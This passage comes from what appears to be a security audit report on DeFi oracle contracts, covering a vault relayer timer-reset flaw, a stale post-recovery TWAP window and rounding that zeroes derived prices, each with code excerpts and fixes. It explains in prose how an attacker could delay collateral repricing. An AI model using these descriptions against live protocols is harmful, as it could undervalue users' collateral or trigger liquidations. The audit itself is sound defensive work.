  if (referencePrice == 0) return;

  uint256 minimumPrice =
    FixedPointMathLib.mulDivDownFullPrecision(referencePrice, BPS - MAX_SINGLE_FEED_DAILY_LOW_DECREASE_BPS, BPS);
  if (_currentPrice < minimumPrice) {
    revert SingleFeedDailyLowDecreaseTooLarge();
  }
}
```

Alternatively, if the intended safety model requires consecutive daily observations, extend `_requirePopulatedPessimisticWindow()` to enforce a fully populated prior-day low in two-day mode before permitting pessimistic reads. This keeps the oracle fail-closed until the required window is repopulated after a gap. Either approach ensures the downside clamp remains active when keeper liveness is weakest.

<a id="l-17-permissionless-no-op-relayer-updates-can-delay-vault-collateral-repricing"></a>

## <span style="color:#3b82f6; font-weight:700;">L-17</span> Permissionless no-op relayer updates can delay vault collateral repricing

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

This finding was identified in the upstream commit 8f948fd3 in review [919d6424](/scans/919d6424-5eef-4929-b222-54c88701384c?finding=2200a808-e4b5-4707-a5ca-6d1d55ea04b3)

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#3b82f6; font-weight:600;">Low</span> × Likelihood: <span style="color:#eab308; font-weight:600;">Medium</span>

### Summary
The vault relayer's `updatePricePerFullShare()` function permits any caller to reset the one-hour repricing timer even when the live share price equals the already-accepted value. This allows an attacker to delay the next legitimate upward share-price update, keeping vault-backed collateral undervalued for an additional repricing window and reducing user borrowing capacity or prolonging liquidation eligibility.

### Description
The vault relayer caches an `acceptedPricePerFullShare` that downstream collateral oracles use to value vault positions. Upward share-price changes are rate-limited to 1% per hour by checking `block.timestamp` against `lastPricePerFullShareUpdateTime + PRICE_PER_FULL_SHARE_UPDATE_DELAY` before allowing increases. However, `_updatePricePerFullShare()` in `AbstractVeloVaultRelayer.sol:121-159` only special-cases zero values and price increases. When the live share price equals the current accepted value, execution falls through to the unconditional write that updates both `acceptedPricePerFullShare` and `lastPricePerFullShareUpdateTime`, emits `UpdatePricePerFullShare`, and returns `true`.

This behavior conflicts with the documented purpose of `lastPricePerFullShareUpdateTime`, which the interface comment describes as the timestamp of the latest accepted price-per-full-share update. By resetting the timestamp without changing the cached value, a no-op call artificially extends the delay window. When the vault share price subsequently rises, the next refresh attempt at line 137 encounters the freshly updated timestamp, fails the delay check, and returns `false` without updating `acceptedPricePerFullShare`. The read path in `_calculatePriceValue()` continues using the stale lower cached value, and that underpriced result propagates through the delayed oracle into collateral pricing.

The entry point is fully permissionless: anyone can call `updatePricePerFullShare()` during a flat-price window. The attack is cheap to execute and requires no privileged role, but it depends on timing—the attacker must call the function while live and accepted prices are equal and before a subsequent upward move is processed. Once the vault share price is already above the accepted value, further no-op resets have no effect because upward updates take the early-return branch.

### Impact Explanation
A public caller can hold a vault relayer on an older accepted share price for up to one additional repricing window after the vault share price rises. Vault-backed collateral remains temporarily undervalued in downstream protocols, which reduces users' effective borrowing or withdrawal headroom and can keep positions near liquidation thresholds eligible for liquidation longer than intended. The attack does not enable collateral overvaluation or direct fund theft, and the delay is bounded to one extra window per successful reset.

### Likelihood Explanation
The function is permissionless and costs only a transaction fee to invoke, but the exploit requires coordinating the reset during a flat-price period and before the protocol processes an upward share-price move. Vault share prices often remain stable for intervals, making the equality window realistic, yet the overall scenario depends on timing.

### Affected Code
<details>
<summary>

[src/contracts/oracles/AbstractVeloVaultRelayer.sol:121-159](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/AbstractVeloVaultRelayer.sol#L121-L159)

</summary>

```solidity
      lastPricePerFullShareUpdateTime = block.timestamp;

      emit UpdatePricePerFullShare(0);

      return true;
    }

    if (_acceptedPricePerFullShare == 0) {
      acceptedPricePerFullShare = _pricePerFullShare;
      lastPricePerFullShareUpdateTime = block.timestamp;

      emit UpdatePricePerFullShare(_pricePerFullShare);

      return true;
    }

    if (_pricePerFullShare > _acceptedPricePerFullShare) {
      if (block.timestamp < lastPricePerFullShareUpdateTime + PRICE_PER_FULL_SHARE_UPDATE_DELAY) {
        return false;
      }

      uint256 _maxPricePerFullShare =
        (_acceptedPricePerFullShare * (_BPS + MAX_PRICE_PER_FULL_SHARE_INCREASE_BPS)) / _BPS;
      if (_pricePerFullShare > _maxPricePerFullShare) {
        _pricePerFullShare = _maxPricePerFullShare;
      }
    }

    acceptedPricePerFullShare = _pricePerFullShare;
    lastPricePerFullShareUpdateTime = block.timestamp;

    emit UpdatePricePerFullShare(_pricePerFullShare);

    return true;
  }

  /// @notice Virtual function to be implemented by child contracts
  function _getPricePerFullShare() internal view virtual returns (uint256 _pricePerFullShare);
}
```
</details>

  - `_updatePricePerFullShare()`
  - `lastPricePerFullShareUpdateTime`
  - `acceptedPricePerFullShare`

<details>
<summary>

[src/contracts/oracles/AbstractVeloVaultRelayer.sol:78-80](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/AbstractVeloVaultRelayer.sol#L78-L80)

</summary>

```solidity
  /// @inheritdoc IAbstractVeloVaultRelayer
  function updatePricePerFullShare() external returns (bool _updated) {
    return _updatePricePerFullShare();
```
</details>

  - `updatePricePerFullShare()`

<details>
<summary>

[src/contracts/oracles/AbstractVeloVaultRelayer.sol:74-76](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/AbstractVeloVaultRelayer.sol#L74-L76), [src/contracts/oracles/AbstractVeloVaultRelayer.sol:92-100](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/AbstractVeloVaultRelayer.sol#L92-L100)

</summary>

```solidity
  function read() external view returns (uint256 _result) {
    return _getPriceValue(veloLpOracle.getCurrentPoolPrice(true));
  }

... [lines 77-91 truncated]


  function _calculatePriceValue(uint256 _veloLpPrice) internal view returns (uint256 _price) {
    // # of velo LP tokens in 1 yvToken
    uint256 _veloLpBalance = acceptedPricePerFullShare;
    if (_veloLpPrice != 0 && _veloLpBalance > type(uint256).max / _veloLpPrice) {
      return 0;
    }

    _price = (_veloLpBalance * _veloLpPrice) / 1e8;
```
</details>

  - `read()`
  - `_calculatePriceValue()`

### Recommendation
Treat equality between `_pricePerFullShare` and `_acceptedPricePerFullShare` as a true no-op by returning early without updating `lastPricePerFullShareUpdateTime` or emitting an event. This preserves the intended one-hour rate limit on real upward repricing while removing the ability to reset the timer with a zero-change call:

```diff
  function _updatePricePerFullShare() internal returns (bool _updated) {
    uint256 _pricePerFullShare = _getPricePerFullShare();
    uint256 _acceptedPricePerFullShare = acceptedPricePerFullShare;

+   // Return early without mutating state when no change occurs
+   if (_pricePerFullShare == _acceptedPricePerFullShare) {
+     return false;
+   }

    if (_pricePerFullShare == 0) {
      acceptedPricePerFullShare = 0;
      lastPricePerFullShareUpdateTime = block.timestamp;
      emit UpdatePricePerFullShare(0);
      return true;
    }

    if (_acceptedPricePerFullShare == 0) {
      acceptedPricePerFullShare = _pricePerFullShare;
      lastPricePerFullShareUpdateTime = block.timestamp;
      emit UpdatePricePerFullShare(_pricePerFullShare);
      return true;
    }

    if (_pricePerFullShare > _acceptedPricePerFullShare) {
      if (block.timestamp < lastPricePerFullShareUpdateTime + PRICE_PER_FULL_SHARE_UPDATE_DELAY) {
        return false;
      }
      // ... rest of increase logic
    }

    acceptedPricePerFullShare = _pricePerFullShare;
    lastPricePerFullShareUpdateTime = block.timestamp;
    emit UpdatePricePerFullShare(_pricePerFullShare);
    return true;
  }
```

More broadly, consider only refreshing `lastPricePerFullShareUpdateTime` when `acceptedPricePerFullShare` actually changes, ensuring the timestamp accurately reflects meaningful state updates.

<a id="l-18-single-feed-recovery-gating-does-not-require-a-fully-post-recovery-twap-window"></a>

## <span style="color:#3b82f6; font-weight:700;">L-18</span> Single-feed recovery gating does not require a fully post-recovery TWAP window

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

This finding was identified in the upstream commit 8f948fd3 in review [919d6424](/scans/919d6424-5eef-4929-b222-54c88701384c?finding=d8088caf-84c5-4b04-be1f-ec16f2cbedac)

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#3b82f6; font-weight:600;">Low</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
After an Optimism sequencer restart, the oracle correctly enforces Chainlink's one-hour grace period and requires at least one `updatePrice()` call before serving pessimistic prices. However, in single-feed deployments, the code does not verify that the Velodrome observations used to derive the missing token price are also post-recovery. An honest operator update after the grace period can cache a price computed from a mix of fresh Chainlink data and pre-recovery reserve ratios, temporarily overstating collateral value during the recovery window.

### Description
In single-feed mode, one token price comes from Chainlink while the other is derived from Velodrome TWAP observations via `_getTwapDerivedTokenPrice()`. The sequencer recovery logic in `getChainlinkPrice()` calls `_checkSequencerUpAndGracePeriodOver()` to enforce the one-hour delay and gate Chainlink reads. Separately, `_getAdjustedPrice()` requires that `lastPriceUpdateTime > sequencerStartedAt`, ensuring that at least one `updatePrice()` call has occurred after recovery before the pessimistic pricing path can resume.

The issue arises because `_getTwapStartIndex()` and `_getAverageReserves()` only validate:

- Latest observation recency within `maxTwapObservationInterval`
- Per-interval spacing below `maxTwapObservationInterval`

Neither function verifies that the observations used for pricing are strictly post-recovery. With a `points`-wide TWAP window, the oracle can satisfy both freshness checks while still sampling reserve ratios from before the sequencer restart. When `getTokenPrices()` combines the fresh Chainlink price for the known token with a derived price computed from this mixed-window TWAP, the result reflects pre-recovery market conditions for the unfed token. Because `_updatePrice()` persists the first price of each day unconditionally, this contaminated valuation can become the cached `dailyLow` and be served through `getCurrentPoolPrice(true)` until a later update or cache expiration.

The downstream flow for vault relayers expects pessimistic pricing to reopen only after a fully clean post-recovery update. Here, the oracle reopens as soon as `lastPriceUpdateTime` is post-recovery, even though the live price written at that timestamp was computed from a partially stale TWAP window. A borrower can then benefit from overstated collateral during the recovery window or avoid timely liquidation.

For volatile single-feed pools, `_capVolatileSingleFeedPrice()` limits LP value to the current fed-side reserve value, materially constraining the overvaluation. For stable pools, `_validateStablePriceDeviation()` reverts when token prices differ by more than the configured bound, which cannot exceed 1.05e18. These mitigations bound the realistic harm, downgrading the issue from a broader oracle-integrity failure to a limited recovery-window risk.

### Impact Explanation
The oracle can reopen pessimistic pricing after sequencer recovery using a price derived from a TWAP window that still contains pre-recovery Velodrome observations. This allows collateral to be valued higher than it should be during the immediate post-recovery period, giving borrowers more credit or delaying liquidations. Built-in caps on volatile single-feed pools and deviation checks on stable pools materially limit the overvaluation, so the issue manifests as a bounded temporary mispricing rather than large-scale bad debt.

### Likelihood Explanation
The code path is active in single-feed deployments and the behavior is reproducible. However, exploitation requires a real sequencer outage, meaningful price movement during the outage, and an honest operator calling `updatePrice()` after the grace period but before a fully post-recovery TWAP window has accumulated. The decisive cache write is operator-only, so an untrusted attacker cannot force it directly.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:348-375](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L348-L375)

</summary>

```solidity
  function getChainlinkPrice(uint256 _tokenIndex) public view returns (uint256 currentPrice) {
    address feedAddress;
    uint256 heartbeat;
    if (_tokenIndex == 0) {
      feedAddress = token0Feed;
      heartbeat = token0Heartbeat;
    } else {
      feedAddress = token1Feed;
      heartbeat = token1Heartbeat;
    }

    // pull latest data
    (, int256 price,, uint256 updatedAt,) = IChainlinkOracle(feedAddress).latestRoundData();

    // if a price is older than our preset heartbeat, we're in trouble
    if (block.timestamp - updatedAt > heartbeat) {
      revert PriceStale();
    }

    // you mean we can't have negative prices?
    if (price <= 0) {
      revert PriceInvalid();
    }

    _checkSequencerUpAndGracePeriodOver();

    currentPrice = uint256(price);
  }
```
</details>

  - `getChainlinkPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:403-424](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L403-L424)

</summary>

```solidity
  function getTokenPrices() public view returns (uint256 price0, uint256 price1) {
    // check if we have chainlink feeds or TWAP for each token
    if (token0Feed != address(0)) {
      price0 = getChainlinkPrice(0); // returned with 8 decimals
      if (token1Feed != address(0)) {
        price1 = getChainlinkPrice(1); // returned with 8 decimals
      } else {
        // derive token1's price by averaging each sampled token1/token0 price
        price1 = _getTwapDerivedTokenPrice(token0, price0);
        if (price1 == 0) {
          revert InvalidDerivedPrice();
        }
      }
    } else if (token1Feed != address(0)) {
      price1 = getChainlinkPrice(1); // returned with 8 decimals
      // derive token0's price by averaging each sampled token0/token1 price
      price0 = _getTwapDerivedTokenPrice(token1, price1);
      if (price0 == 0) {
        revert InvalidDerivedPrice();
      }
    }
  }
```
</details>

  - `getTokenPrices()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:431-460](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L431-L460)

</summary>

```solidity
  function updatePrice() external {
    // don't let just anyone update deez prices
    if (!operator[msg.sender]) {
      revert NotOperator();
    }
    _updatePrice();
  }

  // internal logic to update our stored daily low pool prices
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);
    if (currentPrice == 0) {
      revert InvalidLpPrice();
    }

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    bool isFirstUpdate = dailyUpdates[day] == 0;
    dailyUpdates[day] += 1;
    lastPriceUpdateTime = block.timestamp;

    // store price if it's today's low
    uint256 todaysLow = dailyLow[day];
    if (isFirstUpdate || currentPrice < todaysLow) {
      _validateSingleFeedDailyLowDecrease(currentPrice, day, todaysLow);
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
    }
  }
```
</details>

  - `updatePrice()`
  - `_updatePrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:467-505](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L467-L505)

</summary>

```solidity
  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    uint256 sequencerStartedAt = _checkSequencerUpAndGracePeriodOver();
    if (lastPriceUpdateTime <= sequencerStartedAt) {
      revert NoPostSequencerRecoveryPriceUpdate();
    }
    if (block.timestamp - lastPriceUpdateTime > maxPessimisticPriceAge) {
      revert PessimisticPriceStale();
    }

    // start off with our standard price
    uint256 day = currentDay();

    // if we haven't updated yet today, pretend it's yesterday instead
    if (dailyUpdates[day] == 0) {
      if (day == 0) {
        revert NoRecentPriceUpdates();
      }
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

    _requirePopulatedPessimisticWindow(day);

    adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day]);

    if (day > 0 && dailyUpdates[day - 1] > 0) {
      adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day - 1]);
    }

    if (useThreeDayLow && day > 1 && dailyUpdates[day - 2] > 0) {
      adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day - 2]);
    }

    if (adjustedPrice == 0) {
      revert NoValidPriceUpdates();
    }
  }
```
</details>

  - `_getAdjustedPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:666-736](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L666-L736)

</summary>

```solidity
  function _getTwapDerivedTokenPrice(
    address _knownToken,
    uint256 _knownTokenPrice
  ) internal view returns (uint256 twapPrice) {
    IVeloPool poolContract = IVeloPool(pool);
    bool knownTokenIsToken0 = _knownToken == token0;

    (uint256 i, uint256 length) = _getTwapStartIndex(poolContract);

    for (; i < length;) {
      (uint256 reserve0Average, uint256 reserve1Average) = _getAverageReserves(poolContract, i);
      (uint256 knownReserve, uint256 derivedReserve) =
        _getNormalizedReservePair(knownTokenIsToken0, reserve0Average, reserve1Average);
      if (knownReserve == 0 || derivedReserve == 0) {
        revert InvalidDerivedPrice();
      }

      if (stable) {
        (uint256 knownDerivative, uint256 derivedDerivative) =
          _getScaledStableDerivativePair(knownReserve, derivedReserve);
        if (knownDerivative == 0 || derivedDerivative == 0) {
          revert InvalidDerivedPrice();
        }
        twapPrice += FixedPointMathLib.mulDivDownFullPrecision(_knownTokenPrice, knownDerivative, derivedDerivative);
      } else {
        twapPrice += FixedPointMathLib.mulDivDownFullPrecision(_knownTokenPrice, knownReserve, derivedReserve);
      }

      unchecked {
        i++;
      }
    }

    twapPrice /= points;
  }

  function _getNormalizedReservePair(
    bool _knownTokenIsToken0,
    uint256 _reserve0,
    uint256 _reserve1
  ) internal view returns (uint256 knownReserve, uint256 derivedReserve) {
    uint256 normalizedReserve0 = _normalizeReserve(_reserve0, decimals0);
    uint256 normalizedReserve1 = _normalizeReserve(_reserve1, decimals1);
    (knownReserve, derivedReserve) =
      _knownTokenIsToken0 ? (normalizedReserve0, normalizedReserve1) : (normalizedReserve1, normalizedReserve0);
  }

  function _getTwapStartIndex(IVeloPool _poolContract) internal view returns (uint256 startIndex, uint256 length) {
    length = _poolContract.observationLength() - 1;
    startIndex = length - points;

    IVeloPool.Observation memory latestObservation = _poolContract.observations(length);
    if (block.timestamp - latestObservation.timestamp > maxTwapObservationInterval) {
      revert TwapObservationTooOld();
    }
  }

  function _getAverageReserves(
    IVeloPool _poolContract,
    uint256 _index
  ) internal view returns (uint256 reserve0Average, uint256 reserve1Average) {
    IVeloPool.Observation memory nextObservation = _poolContract.observations(_index + 1);
    IVeloPool.Observation memory currentObservation = _poolContract.observations(_index);
    uint256 timeElapsed = nextObservation.timestamp - currentObservation.timestamp;
    if (timeElapsed > maxTwapObservationInterval) {
      revert TwapObservationIntervalTooLong();
    }

    reserve0Average = (nextObservation.reserve0Cumulative - currentObservation.reserve0Cumulative) / timeElapsed;
    reserve1Average = (nextObservation.reserve1Cumulative - currentObservation.reserve1Cumulative) / timeElapsed;
  }
```
</details>

  - `_getTwapDerivedTokenPrice()`
  - `_getTwapStartIndex()`
  - `_getAverageReserves()`

### Recommendation
Thread `sequencerStartedAt` into the single-feed TWAP path and revert unless every observation interval used for pricing is fully post-recovery. At minimum, reject a TWAP window whose starting observation is at or before recovery; ideally also reject any interval that straddles `sequencerStartedAt` before allowing live reads or `updatePrice()`. This preserves the intended fail-closed recovery model for both live and pessimistic pricing.

Modify `_getTwapStartIndex()` to accept `sequencerStartedAt` and verify that the oldest sampled observation is strictly newer than recovery:

```solidity
function _getTwapStartIndex(
  IVeloPool _poolContract,
  uint256 _sequencerStartedAt
) internal view returns (uint256 startIndex, uint256 length) {
  length = _poolContract.observationLength() - 1;
  startIndex = length - points;

  IVeloPool.Observation memory latestObservation = _poolContract.observations(length);
  if (block.timestamp - latestObservation.timestamp > maxTwapObservationInterval) {
    revert TwapObservationTooOld();
  }

  IVeloPool.Observation memory startObservation = _poolContract.observations(startIndex);
  if (startObservation.timestamp <= _sequencerStartedAt) {
    revert TwapObservationNotPostRecovery();
  }
}
```

Update `_getTwapDerivedTokenPrice()` to call `_checkSequencerUpAndGracePeriodOver()` and pass the result to `_getTwapStartIndex()`. For stronger safety, also validate in `_getAverageReserves()` that each interval does not straddle `sequencerStartedAt`, ensuring no observation used for reserve averaging predates the recovery timestamp. This approach aligns the single-feed TWAP path with the sequencer recovery guarantees already enforced on the Chainlink side.

<a id="l-19-per-sample-twap-flooring-can-zero-out-the-minimum-representable-derived-price"></a>

## <span style="color:#3b82f6; font-weight:700;">L-19</span> Per-sample TWAP flooring can zero out the minimum representable derived price

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

This finding was identified in the upstream commit 8f948fd3 in review [919d6424](/scans/919d6424-5eef-4929-b222-54c88701384c?finding=84097b58-c705-4192-9d26-f47d7e28ad43)

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
The oracle computes a TWAP-derived token price by truncating each sampled observation to 8 decimals before averaging, which can return zero even when the correct average still rounds down to one unit. This causes single-feed pools at the bottom of the price range to revert on all pricing calls, blocking live LP valuation and keeper updates until the cached pessimistic price becomes stale and unusable.

### Description
`_getTwapDerivedTokenPrice()` in `src/contracts/oracles/PessimisticVeloSingleOracle.sol:666-699` derives a token price for single-feed pools by sampling historical reserve ratios from the Velodrome pool's observations array. For each observation, the function calculates a derived token price using `FixedPointMathLib.mulDivDownFullPrecision(...)`, which returns an 8-decimal result rounded down, and adds it to `twapPrice`. After the loop completes, the accumulated value is divided by `points` to obtain the average.

This implementation rounds each sample independently before averaging, losing up to nearly `points` units of 8-decimal precision across the accumulation. When the true average would round down to exactly one raw Chainlink unit (the minimum nonzero 8-decimal value), the per-sample truncation can cause the sum to fall below `points`, yielding zero after division.

Once `_getTwapDerivedTokenPrice()` returns zero, `getTokenPrices()` in `src/contracts/oracles/PessimisticVeloSingleOracle.sol:403-424` reverts with `InvalidDerivedPrice()`. This revert propagates into `_getFairReservesPricing()` at `src/contracts/oracles/PessimisticVeloSingleOracle.sol:526-552`, which prevents `getCurrentPoolPrice(false)` from returning a valid LP price. The failure also blocks `_updatePrice()` at `src/contracts/oracles/PessimisticVeloSingleOracle.sol:440-458`, preventing the keeper from refreshing `dailyLow`. Once `maxPessimisticPriceAge` is exceeded without a successful update, `_getAdjustedPrice()` reverts with `PessimisticPriceStale()`, rendering pessimistic pricing unavailable and causing downstream relayers to return invalid data or revert for the affected collateral market.

The flaw is specific to single-feed mode. Dual-feed pools obtain both token prices directly from Chainlink and bypass the TWAP reserve-ratio path entirely.

### Impact Explanation
An affected single-feed pool becomes unable to return a live LP price or accept keeper `updatePrice()` calls even though the correctly averaged derived token price is still representable in 8 decimals. Once the cached pessimistic price ages past `maxPessimisticPriceAge`, downstream relayers depending on this oracle will return invalid data or revert for that collateral market, effectively freezing valuations that rely on the oracle until the market conditions shift out of the vulnerable price range.

### Likelihood Explanation
Triggering the bug requires single-feed mode, TWAP reserve ratios over the sampled window such that the correctly rounded derived price would be exactly one raw Chainlink unit, and no second Chainlink feed bypassing the TWAP path. An attacker can only influence this indirectly by moving and sustaining pool reserves over multiple observations, or the issue can arise naturally if the derived asset trades in that extreme price band, making practical occurrence uncommon.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:666-699](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L666-L699)

</summary>

```solidity
  function _getTwapDerivedTokenPrice(
    address _knownToken,
    uint256 _knownTokenPrice
  ) internal view returns (uint256 twapPrice) {
    IVeloPool poolContract = IVeloPool(pool);
    bool knownTokenIsToken0 = _knownToken == token0;

    (uint256 i, uint256 length) = _getTwapStartIndex(poolContract);

    for (; i < length;) {
      (uint256 reserve0Average, uint256 reserve1Average) = _getAverageReserves(poolContract, i);
      (uint256 knownReserve, uint256 derivedReserve) =
        _getNormalizedReservePair(knownTokenIsToken0, reserve0Average, reserve1Average);
      if (knownReserve == 0 || derivedReserve == 0) {
        revert InvalidDerivedPrice();
      }

      if (stable) {
        (uint256 knownDerivative, uint256 derivedDerivative) =
          _getScaledStableDerivativePair(knownReserve, derivedReserve);
        if (knownDerivative == 0 || derivedDerivative == 0) {
          revert InvalidDerivedPrice();
        }
        twapPrice += FixedPointMathLib.mulDivDownFullPrecision(_knownTokenPrice, knownDerivative, derivedDerivative);
      } else {
        twapPrice += FixedPointMathLib.mulDivDownFullPrecision(_knownTokenPrice, knownReserve, derivedReserve);
      }

      unchecked {
        i++;
      }
    }

    twapPrice /= points;
```
</details>

  - `_getTwapDerivedTokenPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:403-424](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L403-L424)

</summary>

```solidity
  function getTokenPrices() public view returns (uint256 price0, uint256 price1) {
    // check if we have chainlink feeds or TWAP for each token
    if (token0Feed != address(0)) {
      price0 = getChainlinkPrice(0); // returned with 8 decimals
      if (token1Feed != address(0)) {
        price1 = getChainlinkPrice(1); // returned with 8 decimals
      } else {
        // derive token1's price by averaging each sampled token1/token0 price
        price1 = _getTwapDerivedTokenPrice(token0, price0);
        if (price1 == 0) {
          revert InvalidDerivedPrice();
        }
      }
    } else if (token1Feed != address(0)) {
      price1 = getChainlinkPrice(1); // returned with 8 decimals
      // derive token0's price by averaging each sampled token0/token1 price
      price0 = _getTwapDerivedTokenPrice(token1, price1);
      if (price0 == 0) {
        revert InvalidDerivedPrice();
      }
    }
  }
```
</details>

  - `getTokenPrices()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:526-552](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L526-L552)

</summary>

```solidity
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = _normalizeReserve(reserve0, decimals0);
    reserve1 = _normalizeReserve(reserve1, decimals1);

    // pull our prices
    (uint256 price0, uint256 price1) = getTokenPrices();

    if (stable) {
      _validateStablePriceDeviation(price0, price1);
      fairReservesPricing =
        _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);
    } else {
      uint256 k = _getVolatileGeometricMean(reserve0, reserve1); // xy = k, p0r0' = p1r1', this is in 1e18
      uint256 p = FixedPointMathLib.sqrt(price0 * 1e16 * price1); // boost this to 1e16 to give us more precision

      // we want k and total supply to have same number of decimals so price has decimals of chainlink oracle
      uint256 totalSupply = poolContract.totalSupply();
      fairReservesPricing = FixedPointMathLib.mulDivDownFullPrecision(2 * p, k, totalSupply) / 1e8;
      fairReservesPricing =
        _capVolatileSingleFeedPrice(fairReservesPricing, totalSupply, reserve0, reserve1, price0, price1);
    }
  }
```
</details>

  - `_getFairReservesPricing()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:440-458](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L440-L458)

</summary>

```solidity
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);
    if (currentPrice == 0) {
      revert InvalidLpPrice();
    }

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    bool isFirstUpdate = dailyUpdates[day] == 0;
    dailyUpdates[day] += 1;
    lastPriceUpdateTime = block.timestamp;

    // store price if it's today's low
    uint256 todaysLow = dailyLow[day];
    if (isFirstUpdate || currentPrice < todaysLow) {
      _validateSingleFeedDailyLowDecrease(currentPrice, day, todaysLow);
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
```
</details>

  - `_updatePrice()`

### Recommendation
Maintain higher internal precision while accumulating TWAP sample prices and round down only once after dividing by `points`. For example, compute each sample price with an additional 18-decimal scaling factor, sum those high-precision values, divide by `points`, then downscale to the 8-decimal oracle unit:

```solidity
function _getTwapDerivedTokenPrice(
  address _knownToken,
  uint256 _knownTokenPrice
) internal view returns (uint256 twapPrice) {
  IVeloPool poolContract = IVeloPool(pool);
  bool knownTokenIsToken0 = _knownToken == token0;

  (uint256 i, uint256 length) = _getTwapStartIndex(poolContract);

  for (; i < length;) {
    (uint256 reserve0Average, uint256 reserve1Average) = _getAverageReserves(poolContract, i);
    (uint256 knownReserve, uint256 derivedReserve) =
      _getNormalizedReservePair(knownTokenIsToken0, reserve0Average, reserve1Average);
    if (knownReserve == 0 || derivedReserve == 0) {
      revert InvalidDerivedPrice();
    }

    if (stable) {
      (uint256 knownDerivative, uint256 derivedDerivative) =
        _getScaledStableDerivativePair(knownReserve, derivedReserve);
      if (knownDerivative == 0 || derivedDerivative == 0) {
        revert InvalidDerivedPrice();
      }
      // Scale _knownTokenPrice up by 1e18 to preserve precision during accumulation
      twapPrice += FixedPointMathLib.mulDivDownFullPrecision(_knownTokenPrice * 1e18, knownDerivative, derivedDerivative);
    } else {
      twapPrice += FixedPointMathLib.mulDivDownFullPrecision(_knownTokenPrice * 1e18, knownReserve, derivedReserve);
    }

    unchecked {
      i++;
    }
  }

  // Divide by points and downscale in one operation
  twapPrice /= (points * 1e18);
}
```

If assets near this price floor are intentionally unsupported, add an explicit deployment-time floor check for single-feed pools so the oracle fails deterministically at configuration time instead of later bricking live pricing.

<a id="l-20-volatile-single-feed-downside-clamp-can-preserve-stale-higher-collateral-prices"></a>

## <span style="color:#3b82f6; font-weight:700;">L-20</span> Volatile single-feed downside clamp can preserve stale higher collateral prices

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

This finding was identified in the upstream commit 8f948fd3 in review [919d6424](/scans/919d6424-5eef-4929-b222-54c88701384c?finding=f323f1e3-eecb-44f1-8c07-3a7cbda78831)

